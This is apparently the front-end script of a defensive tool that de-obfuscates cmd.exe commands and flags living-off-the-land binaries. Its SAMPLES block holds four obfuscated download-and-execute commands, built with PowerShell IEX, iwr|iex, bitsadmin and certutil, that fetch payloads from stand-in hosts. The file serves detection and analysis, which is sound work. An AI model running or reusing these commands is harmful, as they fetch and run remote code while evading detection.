import { deobfuscateCmd } from "../lib/cmdobf.js";
import { explainCommands } from "../lib/lolbins.js";
import { $, copyButton, empty, findingsList, h, live } from "../ui.js";

const SAMPLES = {
  carets: String.raw`c^m^d.exe ,;/c "p^o^w^e""r^s^h^e^l^l -n^op -w h^idden -c I^EX (New-Object Net.WebClient).DownloadString('http://198.51.100.23/a.ps1')"`,
  setvars: String.raw`cmd /V:ON /C "set tq=rshe&& set mv=powe&& set zk=ll -nop -w 1 -c&& set px= iwr http://files.example.net/u.ps1^|iex&& call !mv!!tq!!zk!!px!"`,
  substring: String.raw`%COMSPEC:~-16,1%%COMSPEC:~-1%%COMSPEC:~-13,1% w=bitsadmin&& call %%w%% /transfer j /download http://203.0.113.45/u.exe %PUBLIC%\u.exe`,
  call: String.raw`@echo off
set k=lrxteucim
call %%k:~6,1%%%%k:~4,1%%%%k:~1,1%%%%k:~3,1%%%%k:~5,1%%%%k:~3,1%%%%k:~7,1%%%%k:~0,1%% -urlcache -split -f http://198.51.100.23/p.txt C:\Users\Public\p.exe
start "" C:\Users\Public\p.exe`,
};

const root = document.body.dataset.root ?? "./";

function asText(r, lol) {
  const out = ["De-obfuscated:", r.output, ""];
  if (r.command !== r.output) out.push("Final command:", r.command, "");
  out.push("Steps:", ...r.steps.map((s) => `  - ${s.name}: ${s.detail}`), "", "Findings:");
  for (const f of [...r.findings, ...lol]) out.push(`  [${f.severity}] ${f.title}${f.attack ? ` (${f.attack})` : ""}`);
  return out.join("\n");
}

function render() {
  const raw = $("#input").value;
  if (!raw.trim()) {
    $("#results").replaceChildren(empty("Paste an obfuscated command above, or load a sample."));
    return;
  }
  const r = deobfuscateCmd(raw);
  const lolr = explainCommands(r.command || r.output);
  const lol = lolr.findings.map((f) => ({ severity: f.severity, title: `${f.binary}: ${f.title}`, detail: `${f.explanation} Matched: ${f.match.length > 140 ? `${f.match.slice(0, 140)}…` : f.match}`, attack: f.attack ?? undefined }));
  const encoded = lolr.encodedPresent || /\s-(?:e|ec|en|enc|enco|encod|encode|encodedcommand)\s+[A-Za-z0-9+/=]{16,}/i.test(r.command);

  $("#results").replaceChildren(
    h("div.toolbar.top", {}, h("p.hint", {}, r.changed ? `${r.steps.length} de-obfuscation step${r.steps.length === 1 ? "" : "s"} applied` : "No cmd.exe obfuscation found; the command is shown as is."), h("span.spacer"), copyButton(() => asText(r, lol), "Copy report")),
    h(
      "div.panel",
      {},
      h("div.toolbar.top", {}, h("h2", {}, "De-obfuscated"), h("span.spacer"), copyButton(r.output)),
      h("pre.output", {}, r.output),
      r.command !== r.output
        ? h("div.stack", {}, h("div.toolbar", {}, h("strong", {}, "Final command"), h("span.hint", {}, "set statements that only build the payload removed"), h("span.spacer"), copyButton(r.command)), h("pre.output", {}, r.command))
        : null,
      r.steps.length ? h("ul.steps", {}, r.steps.map((s) => h("li", { title: s.detail }, s.name))) : null,
    ),
    h(
      "div.cols",
      {},
      h("div.panel", {}, h("h2", {}, "Obfuscation techniques"), findingsList(r.findings)),
      h(
        "div.panel",
        {},
        h("h2", {}, "What the command does"),
        lol.length ? findingsList(lol) : empty("No LOLBin patterns recognised in the result."),
        h(
          "p.hint",
          {},
          "Checked with the ",
          h("a", { href: `${root}tools/lolbin-explainer/` }, "LOLBin Explainer"),
          " rules.",
          encoded ? [" It contains an encoded PowerShell payload: open the ", h("a", { href: `${root}tools/powershell-decoder/` }, "PowerShell Decoder"), " to unpack it."] : null,
        ),
      ),
    ),
    r.variables.length
      ? h(
          "div.panel",
          {},
          h("h2", {}, "Variables"),
          h(
            "div.table-wrap",
            {},
            h(
              "table.data",
              {},
              h("thead", {}, h("tr", {}, h("th", {}, "Name"), h("th", {}, "Value"), h("th", {}, "Source"))),
              h("tbody", {}, r.variables.map((v) => h("tr", {}, h("td.mono", {}, v.name), h("td.mono", {}, v.value), h("td", {}, v.source)))),
            ),
          ),
        )
      : null,
  );
}

document.querySelectorAll("[data-sample]").forEach((b) =>
  b.addEventListener("click", () => {
    $("#input").value = SAMPLES[b.dataset.sample];
    render();
  }),
);
$("#clear").addEventListener("click", () => {
  $("#input").value = "";
  render();
});
live([$("#input")], render);
